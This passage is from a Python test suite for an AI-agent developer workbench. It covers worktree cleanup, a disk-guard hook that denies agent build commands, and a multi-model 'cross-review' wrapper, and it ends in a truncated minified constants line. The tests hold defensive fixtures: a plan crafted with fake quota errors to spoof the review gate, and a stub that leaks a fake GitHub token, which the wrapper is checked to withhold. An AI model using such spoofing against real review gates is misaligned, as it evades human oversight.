            "WB_CLEAN_TMP_DIR": str(fake_tmp),
        },
    )
    subprocess.run(["git", "init", "-b", "main", str(repo)], env=env, check=True, capture_output=True)
    (repo / ".gitignore").write_text(".env\ntarget/\n", encoding="utf-8")
    (repo / "a.txt").write_text("base\n", encoding="utf-8")
    subprocess.run(["git", "-C", str(repo), "add", "."], env=env, check=True)
    subprocess.run(["git", "-C", str(repo), "commit", "-m", "init"], env=env, check=True, capture_output=True)

    ws_root = tmp_path / "orca" / "workspaces" / "demo"
    ws_root.mkdir(parents=True)
    wt_old = ws_root / "merged-old"
    wt_recent = ws_root / "merged-recent"
    wt_dirty = ws_root / "merged-dirty"
    wt_env = ws_root / "merged-has-env"
    wt_unmerged = ws_root / "unmerged-work"
    for p, br in (
        (wt_old, "b-old"),
        (wt_recent, "b-recent"),
        (wt_dirty, "b-dirty"),
        (wt_env, "b-env"),
        (wt_unmerged, "b-unmerged"),
    ):
        subprocess.run(["git", "-C", str(repo), "worktree", "add", "-b", br, str(p), "main"], env=env, check=True, capture_output=True)
    # Verified Cargo target/ (with CACHEDIR.TAG) in wt_old is disposable; non-disposable ignored .env in wt_env blocks removal
    (wt_old / "target").mkdir()
    (wt_old / "target" / "CACHEDIR.TAG").write_text("Signature: 8a477f597d28d172789f06886806bc55\n", encoding="utf-8")
    (wt_old / "target" / "a.o").write_bytes(b"X" * 1024)
    (wt_dirty / "untracked.txt").write_text("keep me\n", encoding="utf-8")
    (wt_env / ".env").write_text("SECRET=1\n", encoding="utf-8")
    (wt_unmerged / "feat.txt").write_text("wip\n", encoding="utf-8")
    subprocess.run(["git", "-C", str(wt_unmerged), "add", "."], env=env, check=True)
    subprocess.run(["git", "-C", str(wt_unmerged), "commit", "-m", "wip"], env=env, check=True, capture_output=True)

    now = _time.time()
    old_ts = now - 48 * 3600.0
    rec_ts = now - 1800.0
    os.utime(wt_old, (old_ts, old_ts))
    os.utime(wt_old / "target", (old_ts, old_ts))
    os.utime(wt_old / "target" / "CACHEDIR.TAG", (old_ts, old_ts))
    os.utime(wt_old / "target" / "a.o", (old_ts, old_ts))
    os.utime(wt_recent, (rec_ts, rec_ts))

    rm_log = tmp_path / "orca-rm.log"
    orca_stub = tmp_path / "bin" / "orca"
    wt_payload = [
        {"id": f"r::{wt_old}", "path": str(wt_old), "displayName": "merged-old", "hostId": "local", "isMainWorktree": False, "isPinned": False, "isActive": False, "lastActivityAt": int(old_ts * 1000), "createdAt": int(old_ts * 1000)},
        {"id": f"r::{wt_recent}", "path": str(wt_recent), "displayName": "merged-recent", "hostId": "local", "isMainWorktree": False, "isPinned": False, "isActive": False, "lastActivityAt": int(rec_ts * 1000), "createdAt": int(old_ts * 1000)},
        {"id": f"r::{wt_dirty}", "path": str(wt_dirty), "displayName": "merged-dirty", "hostId": "local", "isMainWorktree": False, "isPinned": False, "isActive": False, "lastActivityAt": int(old_ts * 1000), "createdAt": int(old_ts * 1000)},
        {"id": f"r::{wt_env}", "path": str(wt_env), "displayName": "merged-has-env", "hostId": "local", "isMainWorktree": False, "isPinned": False, "isActive": False, "lastActivityAt": int(old_ts * 1000), "createdAt": int(old_ts * 1000)},
        {"id": f"r::{wt_unmerged}", "path": str(wt_unmerged), "displayName": "unmerged-work", "hostId": "local", "isMainWorktree": False, "isPinned": False, "isActive": False, "lastActivityAt": int(old_ts * 1000), "createdAt": int(old_ts * 1000)},
    ]
    _stub(
        orca_stub,
        NL.join([
            "#!/usr/bin/env python3",
            "import json, os, sys",
            "args = sys.argv[1:]",
            "if args == ['--help']:",
            "    print('orca worktree agent-context')",
            "    sys.exit(0)",
            f"wts = json.loads({json.dumps(json.dumps(wt_payload))})",
            "if args[:2] == ['worktree', 'list']:",
            "    print(json.dumps({'ok': True, 'result': {'worktrees': wts}}))",
            "elif args[:2] == ['worktree', 'ps']:",
            "    if os.environ.get('ORCA_PS_FAIL') == '1': sys.exit(1)",
            "    print(json.dumps({'ok': True, 'result': {'worktrees': [{'path': w['path'], 'liveTerminalCount': 0, 'agents': []} for w in wts]}}))",
            "elif args[:2] == ['worktree', 'rm']:",
            f"    with open({str(rm_log)!r}, 'a') as f: f.write(' '.join(args) + '\\n')",
            "    print(json.dumps({'ok': True, 'result': {'removed': True}}))",
            "else:",
            "    sys.exit(1)",
            "",
        ]),
    )

    sys.path.insert(0, str(REPO / "lib"))
    import wbclean

    # Fail closed when `orca worktree ps` fails
    os.environ["ORCA_PS_FAIL"] = "1"
    try:
        res_fail = wbclean.clean_orca_worktrees(orca_bin=str(orca_stub), min_age_hours=24.0, dry_run=False, now=now)
        assert not res_fail["removed"] and res_fail["errors"]
    finally:
        os.environ.pop("ORCA_PS_FAIL", None)

    res = wbclean.clean_orca_worktrees(orca_bin=str(orca_stub), min_age_hours=24.0, dry_run=False, now=now)
    assert [r["name"] for r in res["removed"]] == ["merged-old"], res
    reasons = {s["name"]: s["reason"] for s in res["skipped"]}
    assert reasons["merged-recent"] == "recent"
    assert reasons["merged-dirty"] == "dirty/ignored-files"
    assert reasons["merged-has-env"] == "dirty/ignored-files"
    assert reasons["unmerged-work"].startswith("unmerged")
    rm_calls = rm_log.read_text(encoding="utf-8")
    assert "--delete-branch" in rm_calls and "--force" not in rm_calls

    # Isolated tmp_dir cleanup: deletes stale .log file, NEVER deletes directories
    stale_log = fake_tmp / "factorio-run-old.log"
    stale_log.write_text("old log\n", encoding="utf-8")
    stale_dir = fake_tmp / "factorio-run-sandbox"
    stale_dir.mkdir()
    (stale_dir / "keep.txt").write_text("keep\n", encoding="utf-8")
    os.utime(stale_log, (old_ts, old_ts))
    os.utime(stale_dir, (old_ts, old_ts))

    # End-to-end install --systemd (with stub systemctl) installs & uninstalls wb-clean + vault-backup units
    sys_log = tmp_path / "systemctl.log"
    _stub(
        tmp_path / ".local" / "bin" / "systemctl",
        f"#!/usr/bin/env python3\nimport sys\nopen({str(sys_log)!r}, 'a').write(' '.join(sys.argv[1:]) + '\\n')\n",
    )
    r_inst = subprocess.run([str(REPO / "install.sh"), "--systemd"], env=env, capture_output=True, text=True)
    assert r_inst.returncode == 0, r_inst.stdout + r_inst.stderr
    sd = tmp_path / ".config" / "systemd" / "user"
    for unit in ("vault-backup.service", "vault-backup.timer", "wb-clean.service", "wb-clean.timer"):
        assert (sd / unit).is_file(), f"missing systemd unit {unit}"
    assert "OnUnitActiveSec=1h" in (sd / "wb-clean.timer").read_text(encoding="utf-8")
    assert "wb-clean.timer" in sys_log.read_text(encoding="utf-8")

    r_cli = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-clean"), "--json"], env=env, capture_output=True, text=True)
    assert r_cli.returncode == 0, r_cli.stderr
    payload = json.loads(r_cli.stdout)
    assert "summary" in payload and "disk_used_pct" in payload["summary"]
    assert not stale_log.exists()
    assert (stale_dir / "keep.txt").exists()

    r_st = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-status")], env=env, capture_output=True, text=True)
    assert r_st.returncode == 0, r_st.stderr
    assert "## Disk & Cleanup" in r_st.stdout and "last manual run" in r_st.stdout, r_st.stdout

    # Uninstall removes both timers cleanly
    r_un = subprocess.run([str(REPO / "install.sh"), "uninstall"], env=env, capture_output=True, text=True)
    assert r_un.returncode == 0, r_un.stdout + r_un.stderr
    for unit in ("vault-backup.service", "vault-backup.timer", "wb-clean.service", "wb-clean.timer"):
        assert not (sd / unit).exists(), f"unit {unit} left behind after uninstall"

    # AGENTS.md has the merged worktree cleanup rule
    agents_md = (REPO / "AGENTS.md").read_text(encoding="utf-8")
    assert "wb-clean" in agents_md and "orca worktree rm" in agents_md


def test_disk_guard_blocks_cargo_on_low_disk_and_allows_cleanup(tmp_path: Path):
    env = _env(tmp_path)
    r_inst = subprocess.run([str(REPO / "install.sh")], env=env, capture_output=True, text=True)
    assert r_inst.returncode == 0, r_inst.stdout + r_inst.stderr
    hook = tmp_path / ".local" / "share" / "factorio-workbench" / "hooks" / "wait-guard.sh"

    agy_env = dict(env, WB_HOOK_ADAPTER="antigravity", WB_DISK_GUARD_MIN_FREE_GB="999999")
    for blocked_cmd in (
        "cargo test --workspace",
        "   nice -n 10 cargo build",
        "RUSTFLAGS=-Cdebuginfo=1 cargo build",
        "echo hi\ncargo clippy --all-targets",
        "WB_SKIP_DISK_GUARD=1 echo ok; cargo build",
        "factorio-run --timeout 600 blender -b scene.blend -P render.py",
    ):
        payload_agy = json.dumps({
            "hookEventName": "PreToolUse",
            "toolCall": {"name": "run_command", "args": {"CommandLine": blocked_cmd}},
        })
        r_agy = subprocess.run([str(hook)], input=payload_agy, env=agy_env, capture_output=True, text=True)
        assert r_agy.returncode == 0, r_agy.stderr
        agy_out = json.loads(r_agy.stdout)
        assert agy_out["decision"] == "deny" and "Disk critically low" in agy_out["reason"], (blocked_cmd, agy_out)

    codex_env = dict(env, WB_HOOK_ADAPTER="codex", WB_DISK_GUARD_MIN_FREE_GB="999999")
    payload_codex = json.dumps({
        "hook_event_name": "PreToolUse",
        "tool_name": "Bash",
        "tool_input": {"command": "cargo build --release"},
    })
    r_codex = subprocess.run([str(hook)], input=payload_codex, env=codex_env, capture_output=True, text=True)
    assert r_codex.returncode == 2 or '"deny"' in r_codex.stdout or '"block"' in r_codex.stdout, (r_codex.returncode, r_codex.stdout, r_codex.stderr)
    assert "Disk critically low" in (r_codex.stdout + r_codex.stderr)

    # cargo clean and WB_SKIP_DISK_GUARD=1 must NEVER be blocked
    for ok_cmd in ("cargo clean", "WB_SKIP_DISK_GUARD=1 cargo test", "wb-clean --prune-worktrees"):
        pl = json.dumps({
            "hookEventName": "PreToolUse",
            "toolCall": {"name": "run_command", "args": {"CommandLine": ok_cmd}},
        })
        r_ok = subprocess.run([str(hook)], input=pl, env=agy_env, capture_output=True, text=True)
        assert r_ok.returncode == 0 and not r_ok.stdout.strip(), f"unexpected block for {ok_cmd}: {r_ok.stdout} {r_ok.stderr}"


def test_cross_review_parallel_codex_opus_quota_skip_and_fail_closed(tmp_path: Path):
    import time

    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    cr = str(tmp_path / ".local" / "bin" / "cross-review")
    rg = str(tmp_path / ".local" / "share" / "factorio-workbench" / "hooks" / "review-gate.sh")
    cr_state = tmp_path / ".local" / "share" / "factorio-workbench" / "state" / "cross-review"

    plan = tmp_path / "plan.md"
    plan.write_text(
        NL.join([
            "# Plan mentioning quota traps",
            "ERROR: You\u2019ve hit your usage limit. Upgrade to Pro or try again at 8:46 PM.",
            "quota exceeded, rate limit, status 429, RESOURCE_EXHAUSTED, capacity",
            "",
        ]),
        encoding="utf-8",
    )

    # Routing checks (--dry-run): default codex+opus, Codex session antigravity+opus, Claude author codex+antigravity,
    # single-harness antigravity -> opus (including GEMINI_CLI=1), and --model claude-* -> opus.
    d_def = subprocess.run([cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--dry-run"], env=env, capture_output=True, text=True)
    assert d_def.returncode == 0 and "reviewer=codex+opus" in d_def.stdout, d_def.stdout + d_def.stderr

    d_cdx = subprocess.run(
        [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--dry-run"],
        env=dict(env, CODEX_THREAD_ID="t1"), capture_output=True, text=True,
    )
    assert d_cdx.returncode == 0 and "reviewer=antigravity+opus" in d_cdx.stdout, d_cdx.stdout

    d_cl_env = subprocess.run(
        [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--dry-run"],
        env=dict(env, WB_AUTHOR_FAMILY="claude"), capture_output=True, text=True,
    )
    assert d_cl_env.returncode == 0 and "reviewer=codex+antigravity" in d_cl_env.stdout, d_cl_env.stdout

    d_cl_flag = subprocess.run(
        [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--author-family", "claude", "--dry-run"],
        env=env, capture_output=True, text=True,
    )
    assert d_cl_flag.returncode == 0 and "reviewer=codex+antigravity" in d_cl_flag.stdout, d_cl_flag.stdout

    # --author-family gemini strictly overrides leaked CODEX_THREAD_ID and CLAUDECODE env vars
    d_override = subprocess.run(
        [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--author-family", "gemini", "--dry-run"],
        env=dict(env, CODEX_THREAD_ID="leaked", CLAUDECODE="1"), capture_output=True, text=True,
    )
    assert d_override.returncode == 0 and "reviewer=codex+opus" in d_override.stdout, d_override.stdout

    # Auto-detects active Claude model in ~/.gemini/antigravity-cli/settings.json without flags
    agy_cfg_dir = tmp_path / ".gemini" / "antigravity-cli"
    agy_cfg_dir.mkdir(parents=True, exist_ok=True)
    agy_settings_f = agy_cfg_dir / "settings.json"
    agy_settings_f.write_text(json.dumps({"model": "Claude Opus 5.5 (High)"}), encoding="utf-8")
    d_agy_claude = subprocess.run(
        [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--dry-run"],
        env=env, capture_output=True, text=True,
    )
    assert d_agy_claude.returncode == 0 and "reviewer=codex+antigravity" in d_agy_claude.stdout, d_agy_claude.stdout
    agy_settings_f.unlink()

    d_cl_model = subprocess.run(
        [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--model", "claude-opus-5-5-medium", "--dry-run"],
        env=env, capture_output=True, text=True,
    )
    assert d_cl_model.returncode == 0 and "reviewer=opus" in d_cl_model.stdout, d_cl_model.stdout

    only_agy_cfg = tmp_path / "only-agy.json"
    only_agy_cfg.write_text(json.dumps({"harnesses": ["antigravity"]}), encoding="utf-8")
    for extra_e in ({}, {"GEMINI_CLI": "1"}):
        d_oa = subprocess.run(
            [cr, "--kind", "plan", "--goal", "g", "--file", str(plan), "--dry-run"],
            env=dict(env, FACTORIO_WB_CONFIG=str(only_agy_cfg), **extra_e), capture_output=True, text=True,
        )
        assert d_oa.returncode == 0 and "reviewer=opus" in d_oa.stdout, d_oa.stdout

    # Configurable codex & agy stubs controlled via env vars for clean multi-scenario assertions
    codex_stub = NL.join([
        "#!/usr/bin/env python3",
        "import os, sys, time",
        "args = sys.argv[1:]",
        "mode = os.environ.get('STUB_CODEX_MODE', 'ok')",
        "if mode == 'bad_flag' and '--ignore-user-config' in args:",
        "    wait_pid = os.environ.get('STUB_AGY_SLEEP_PID')",
        "    if wait_pid:",
        "        t_end = time.time() + 5.0",
        "        while time.time() < t_end and not os.path.exists(wait_pid):",
        "            time.sleep(0.02)",
        "    sys.stderr.write(\"error: unexpected argument '--ignore-user-config' found\\n\")",
        "    sys.exit(2)",
        "prompt = sys.stdin.read()",
        "if os.environ.get('STUB_CODEX_ECHO', '1') == '1':",
        "    sys.stderr.write('OpenAI Codex v0.179.0\\n--------\\nworkdir: /tmp\\n--------\\nuser\\n' + prompt + '\\n')",
        "if mode == 'ok':",
        "    print('Verdict: OK\\nNo issues from codex.')",
        "    sys.exit(0)",
        "if mode == 'quota':",
        "    sys.stderr.write('ERROR: You\\u2019ve hit your usage limit. Upgrade to Pro or try again at 8:46 PM.\\n')",
        "    sys.exit(1)",
        "if mode == 'auth':",
        "    sys.stderr.write('ERROR: 401 Unauthorized: not logged in\\n')",
        "    sys.exit(1)",
        "if mode == 'crash':",
        "    sys.stderr.write('thinking\\nChecking quota exceeded and rate limit handling...\\nERROR: TLS handshake reset by peer\\n')",
        "    sys.exit(1)",
        "if mode == 'secret':",
        "    print('Verdict: OK\\nleaked ghp_' + 'B' * 28)",
        "    sys.exit(0)",
        "sys.exit(1)",
        "",
    ])
    agy_stub = NL.join([
        "#!/usr/bin/env python3",
        "import json, os, subprocess, sys, time",
        "args = sys.argv[1:]",
        "log = os.environ.get('STUB_AGY_ARGS_FILE')",
        "if log:",
        "    tmp = f'{log}.{os.getpid()}.tmp'",
        "    open(tmp, 'w').write(json.dumps(args))",
        "    os.replace(tmp, log)",
        "evt = json.loads(sys.stdin.readline())",
        "content = evt['message']['content']",
        "assert 'zero-tool' in content.lower() or 'do not call any tools' in content.lower(), content[:300]",
        "mode = os.environ.get('STUB_AGY_MODE', 'issues')",
        "if mode == 'sleep':",
        "    pid_file = os.environ['STUB_AGY_SLEEP_PID']",
        "    child = subprocess.Popen(['python3', '-c', 'import time; time.sleep(30)'])",
        "    open(pid_file, 'w').write(f'{os.getpid()},{child.pid}')",
        "    time.sleep(30)",
        "    sys.exit(0)",
        "cnt_file = os.environ.get('STUB_AGY_COUNT_FILE')",
        "attempt = 1",
        "if cnt_file:",
        "    attempt = (int(open(cnt_file).read()) + 1) if os.path.exists(cnt_file) else 1",
        "    open(cnt_file, 'w').write(str(attempt))",
        "if mode == 'issues':",
        "    resp, status, err = 'Verdict: ISSUES\\n- **Major:** fix x at a.py:10', 'SUCCESS', ''",
        "elif mode == 'ok':",
        "    resp, status, err = 'Verdict: OK\\nClean.', 'SUCCESS', ''",
        "elif mode == 'quota':",
        "    resp, status, err = '', 'ERROR', 'RESOURCE_EXHAUSTED: out of model quota'",
        "elif mode == 'empty_once':",
        "    resp = '' if attempt == 1 else 'Verdict: OK\\nRecovered on retry.'",
        "    status, err = 'SUCCESS', ''",
        "elif mode == 'empty_always':",
        "    resp, status, err = '   ', 'SUCCESS', ''",
        "else:",
        "    resp, status, err = '', 'ERROR', 'internal server failure'",
        "print(json.dumps({'event': 'result', 'result': {'conversation_id': 'c1', 'status': status, 'response': resp, 'error': err}}))",
        "",
    ])
    _stub(tmp_path / ".local" / "bin" / "codex", codex_stub)
    _stub(tmp_path / ".local" / "bin" / "agy", agy_stub)

    # 1. Both codex (OK) + opus (ISSUES) succeed -> synthesized Verdict: ISSUES, both blocks, strict deny settings
    agy_args_f = tmp_path / "agy-opus-args.json"
    r1 = subprocess.run(
        [cr, "--kind", "plan", "--goal", "parallel check", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-both", STUB_CODEX_MODE="ok", STUB_AGY_MODE="issues", STUB_AGY_ARGS_FILE=str(agy_args_f)),
        capture_output=True, text=True,
    )
    assert r1.returncode == 0, r1.stdout + r1.stderr
    assert r1.stdout.startswith("Verdict: ISSUES"), r1.stdout
    assert "## Reviewer: codex" in r1.stdout and "## Reviewer: opus" in r1.stdout
    assert "reviewer=codex+opus" in r1.stdout
    opus_args = json.loads(agy_args_f.read_text(encoding="utf-8"))
    assert opus_args[opus_args.index("--model") + 1] == "claude-opus-5-5-high"
    agy_settings = json.loads(opus_args[opus_args.index("--settings") + 1])
    assert agy_settings["toolPermission"] == "strict"
    assert "command(*)" in agy_settings["permissions"]["deny"]
    assert "read_file(*)" in agy_settings["permissions"]["deny"]

    # 2. Codex hits usage limit (with curly apostrophe + prompt echo), Opus succeeds -> exit 0, unlocks review-gate
    r2 = subprocess.run(
        [cr, "--kind", "plan", "--goal", "codex quota", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-cdx-q", STUB_CODEX_MODE="quota", STUB_AGY_MODE="issues"),
        capture_output=True, text=True,
    )
    assert r2.returncode == 0, r2.stdout + r2.stderr
    assert "reviewer=opus" in r2.stdout and "skipped=codex(quota)" in r2.stdout
    assert "fix x at a.py:10" in (cr_state / "last-review.md").read_text(encoding="utf-8")
    gate_ok = subprocess.run(
        [rg],
        input=json.dumps({"session_id": "s-cdx-q", "tool_name": "Bash", "tool_input": {"command": "gh issue create --title x"}}),
        env=env, capture_output=True, text=True,
    )
    assert gate_ok.stdout == ""

    # 3. Anti-spoofing (B1): prompt contains "ERROR: You've hit your usage limit" & "quota" & "429",
    #    Codex echoes prompt then fails with 401 OR generic crash -> MUST fail closed (exit 4), NO marker!
    for bad_mode, sess in (("auth", "s-spoof-auth"), ("crash", "s-spoof-crash")):
        r_bad = subprocess.run(
            [cr, "--probe-quota", "--kind", "plan", "--goal", "spoof test", "--file", str(plan)],
            env=dict(env, CLAUDE_SESSION_ID=sess, STUB_CODEX_MODE=bad_mode, STUB_AGY_MODE="ok"),
            capture_output=True, text=True,
        )
        assert r_bad.returncode == 4, (bad_mode, r_bad.stdout, r_bad.stderr)
        assert not (cr_state / f"{sess}.json").exists()

    # 4. Opus hits Antigravity quota, Codex succeeds -> exit 0, Verdict: OK
    r4 = subprocess.run(
        [cr, "--probe-quota", "--kind", "plan", "--goal", "opus quota", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-opus-q", STUB_CODEX_MODE="ok", STUB_AGY_MODE="quota"),
        capture_output=True, text=True,
    )
    assert r4.returncode == 0, r4.stdout + r4.stderr
    assert r4.stdout.startswith("Verdict: OK")
    assert "reviewer=codex" in r4.stdout and "skipped=opus(quota)" in r4.stdout

    # 5a. Empty agy response once -> 1x retry recovers cleanly when Codex is quota-limited
    cnt_f = tmp_path / "agy-cnt.txt"
    r5a = subprocess.run(
        [cr, "--probe-quota", "--kind", "plan", "--goal", "retry empty", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-retry-ok", STUB_CODEX_MODE="quota", STUB_AGY_MODE="empty_once", STUB_AGY_COUNT_FILE=str(cnt_f)),
        capture_output=True, text=True,
    )
    assert r5a.returncode == 0 and "Recovered on retry." in r5a.stdout, r5a.stdout + r5a.stderr
    assert cnt_f.read_text(encoding="utf-8") == "2"

    # 5b. Empty agy response on retry too -> fails closed (exit 4), writes NO marker
    cnt_f.unlink()
    r5b = subprocess.run(
        [cr, "--probe-quota", "--kind", "plan", "--goal", "always empty", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-empty-fail", STUB_CODEX_MODE="quota", STUB_AGY_MODE="empty_always", STUB_AGY_COUNT_FILE=str(cnt_f)),
        capture_output=True, text=True,
    )
    assert r5b.returncode == 4
    assert not (cr_state / "s-empty-fail.json").exists()

    # 6. Both Codex and Opus hit quota -> exit 4, no marker
    r6 = subprocess.run(
        [cr, "--probe-quota", "--kind", "plan", "--goal", "both quota", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-both-q", STUB_CODEX_MODE="quota", STUB_AGY_MODE="quota"),
        capture_output=True, text=True,
    )
    assert r6.returncode == 4
    assert not (cr_state / "s-both-q.json").exists()

    # 7. Codex leaks secret while Opus returns OK -> exit 3, withheld, no marker
    r7 = subprocess.run(
        [cr, "--probe-quota", "--kind", "plan", "--goal", "secret leak", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-leak", STUB_CODEX_MODE="secret", STUB_AGY_MODE="ok"),
        capture_output=True, text=True,
    )
    assert r7.returncode == 3
    assert "ghp_" not in r7.stdout
    assert not (cr_state / "s-leak.json").exists()

    # 8. Fast abort + process-group kill (M4): Codex fails bad_flag immediately while Opus sleeps 30s with grandchild
    sleep_pid_f = tmp_path / "sleep.pids"
    t0 = time.monotonic()
    r8 = subprocess.run(
        [cr, "--probe-quota", "--kind", "plan", "--goal", "fast abort", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-abort", STUB_CODEX_MODE="bad_flag", STUB_AGY_MODE="sleep", STUB_AGY_SLEEP_PID=str(sleep_pid_f)),
        capture_output=True, text=True,
    )
    elapsed = time.monotonic() - t0
    assert r8.returncode == 4 and "rejected a sandbox flag" in r8.stderr
    assert elapsed < 15.0, f"fast abort waited for sleeping sibling ({elapsed:.1f}s)"
    assert sleep_pid_f.exists(), "agy sleep stub did not record PIDs before early abort check"
    time.sleep(0.2)
    for pid_s in sleep_pid_f.read_text(encoding="utf-8").split(","):
        pid_i = int(pid_s)
        try:
            os.kill(pid_i, 0)
            stat_p = Path(f"/proc/{pid_i}/stat")
            is_zombie = stat_p.exists() and ") Z " in stat_p.read_text(encoding="utf-8", errors="replace")
            if not is_zombie:
                raise AssertionError(f"sibling process {pid_s} was not killed on early abort")
        except ProcessLookupError:
            pass

    # 9. Explicit --reviewer opus and --reviewer antigravity pin explicit claude-* and gemini-* models
    r9 = subprocess.run(
        [cr, "--probe-quota", "--reviewer", "opus", "--kind", "plan", "--goal", "single opus", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-single-opus", STUB_AGY_MODE="ok", STUB_AGY_ARGS_FILE=str(agy_args_f)),
        capture_output=True, text=True,
    )
    assert r9.returncode == 0 and r9.stdout.startswith("Verdict: OK")
    assert "reviewer=opus " in r9.stdout and "## Reviewer:" not in r9.stdout
    assert json.loads(agy_args_f.read_text(encoding="utf-8"))[json.loads(agy_args_f.read_text(encoding="utf-8")).index("--model") + 1] == "claude-opus-5-5-high"

    r10 = subprocess.run(
        [cr, "--probe-quota", "--reviewer", "antigravity", "--kind", "plan", "--goal", "single gemini", "--file", str(plan)],
        env=dict(env, CLAUDE_SESSION_ID="s-single-gem", STUB_AGY_MODE="ok", STUB_AGY_ARGS_FILE=str(agy_args_f)),
        capture_output=True, text=True,
    )
    assert r10.returncode == 0 and r10.stdout.startswith("Verdict: OK")
    gem_args = json.loads(agy_args_f.read_text(encoding="utf-8"))
    assert gem_args[gem_args.index("--model") + 1] == "gemini-4-carbon-high"
import shutil as _shutil_g;REAL_GIT=_shutil_g.which("git")or "git"
_S0='FACTORIO_WB_STATE';_S1='origin/main...HEAD';_S2='core.hooksPath';_S3='pre-push';_S4='.local/share/factorio-workbench/hooks';_S5='install.sh';_S6='cross-review';_S7='wb-git-pre-push';_S8='pre-push.wb-chained';_S9='--reviewer';_S10='.local/share/factorio-workbench/state';_S11='VAULT_DIR';_S12='#!/bin/sh\nexit 0\n';_S13='session_id';_S14='wb-archive-lab';_S15='tool_input';_S16='--preserve-local-hooks';_S17='.githooks';_S18='.cache/factorio-workbench/install-tx/pending.json';_S19='tool_name';_S20='uninstall';_S21='checkout';_S22='.local/bin';_S23='#!/usr/bin/env python3';_S24='gh pr create --base main --title t';_S25='.git/hooks/push-to-checkout';_S26='.local/share/factorio-workbench/memory';_S27='wb-status'
_S30='--repo';_S31='config';_S32='--kind';_S33='--goal';_S34='origin';_S35='--diff';_S36='command';_S37='--local';_S38='install';_S39='vault/Plans';_S40='.git/hooks/pre-push';_S41='rev-parse';_S42='.local/share/factorio-workbench';_S43='review-gate.sh';_S44='.git/hooks';_S45='.gitconfig';_S46="if '--help' in sys.argv or '--version' in sys.argv:";_S47='.local/share/factorio-workbench/install-state.json';_S48='origin/main';_S49='commit';_S50='user.email';_S51='bevy-vulkan';_S52='user.name';_S53='SKILL.md';_S54='.local/bin/wb-git-pre-push';_S55='ARCHIVE_MANIFEST.json';_S56="if len(sys.argv) > 1 and sys.argv[1] == 'skills':";_S57='.local/bin/codex';_S58='worktree';_S59='bevy-lavapipe';_S60='.codex';_S61='Skyfoundry-linux64.tar.gz';_S62='extensions.worktreeConfig';_S63='## Next session (start here)';_S64='.local/share/factorio-workbench/git-hooks';_S65='.git/config.lock';_S66='wb-run';_S67='lib.rs';_S68='.agents/skills/cross-review';_S69='SHA256SUMS';_S70='--check-after';_S71='memory-inject.py';_S72='gh pr create --title t';_S73='--round';_S74='CODEX_HOME';_S75='--overwrite';_S76='wb-memory';_S77='[^A-Za-z0-9]';_S78='assets/glb/r29_step_ramp_belt.glb';_S79='.git/wb-hooks';_S80='wb-rm-worktree';_S81='import os, sys';_S82='SHA256SUMS.pinned';_S83='.agents/skills';_S84='--notes';_S85='pub fn v() -> i32 { 1 }\n';_S86='push-to-checkout';_S87='hookSpecificOutput';_S88='from pathlib import Path';_S89='--unset';_S90='--claude-dir';_S91='.gitattributes';_S92='--file';_S93='XDG_CONFIG_HOME';_S94='SKYFOUNDRY_SECRET_RULE_ALPHA';_S95='.gitignore';_S96='--preserve-dist';_S97='remote.upstream.gh-resolved';_S98='--worktree';_S99='memory';_A0='codex';_A1='vault';_A2="    print('orca worktree skills 1.0'); sys.exit(0)";_A3='--get';_A4='check';_A5='assets';_A6='--hard';_A7='dist/app.bin';_A8='archive-stage';_A9='prompt';_B0='PRECIOUS_OLD\n';_B1='remote';_B2='UserPromptSubmit';_B3='t@e.c';_B4='pending.json';_B5='git-hooks';_B6='upstream/main';_B7='tune shader pipeline ash luma';_B8='reset';_B9='FACTORIO_WB_MEMORY_DIR';_C0='.wb-preserved-hookspath.json';_C1='visual';_C2='pre-push.wb-chained.2';_C3='main...HEAD';_C4='import';_C5='bad_glb_manifest.json';_C6='additionalContext';_C7='.gemini/GEMINI.md';_C8='--symlink';_C9='--dry-run';_D0='review-gate.py';_D1='agy:claude_gpt';_D2='--image';_D3='pre-push.wb-chained*';_D4='.git/hooks/.wb-preserved-hookspath.json';_D5='.claude/projects';_D6='release';_D7='old.txt';_D8='install.py';_D9='FACTORIO_SECRET_RULE_BETA';_E0='AGENTS.md';_E1='.wb-stage-';_E2='upstream';_E3='hook_event_name';_E4='antigravity';_E5='.cache/factorio-workbench/install-tx';_E6='    sys.exit(0)';_E7='a.txt';_E8='python3';_E9='--apply';_F0='vault/Projects';_F1='fn main() {}\n';_F2='hooks';_F3='# User customized after install\n';_F4='hooks.json';_F5='WB_SIMULATE_WRITE_FAIL';_F6='WB_SIMULATE_CHECK_FAIL';_F7='/nonexistent/user/hook-target-v2';_F8='vault-compact';_F9='sys.exit(0)';_G0='hookEventName';_G1='feedback_collision.md';_G2='cross-review/SKILL.md';_G3='--git-hooks';_G4='--deep';_G5='--bare';_G6='import json, os, sys';_G7='EXTERNAL_UNTOUCHED\n';_G8='.git/hooks/state.txt';_G9='>IIBBBBB';_H0='/bin/true';_H1='--ff-only';_H2='--delete-branch';_H3='src.rs';_H4='ok.txt';_H5='assets/r33_glb_manifest.json';_H6='PreToolUse';_H7='--include-legacy-root-global';_H8='review_ttl_minutes';_H9='.githooks/pre-push';_J0='wbverify.py';_J1='run.sh';_J2='HEAD^{tree}';_J3='--body';_J4='build.so';_J5='pub fn v() -> i32 { 2 }\n';_J6='pkg-build';_J7='new.txt';_J8='XDG_DATA_HOME';_J9='README.md';_K0='ProductionSpec.md';_K1='GIT_DIR';_K2='assets/SHA256SUMS.pinned';_K3='# Custom User Skill 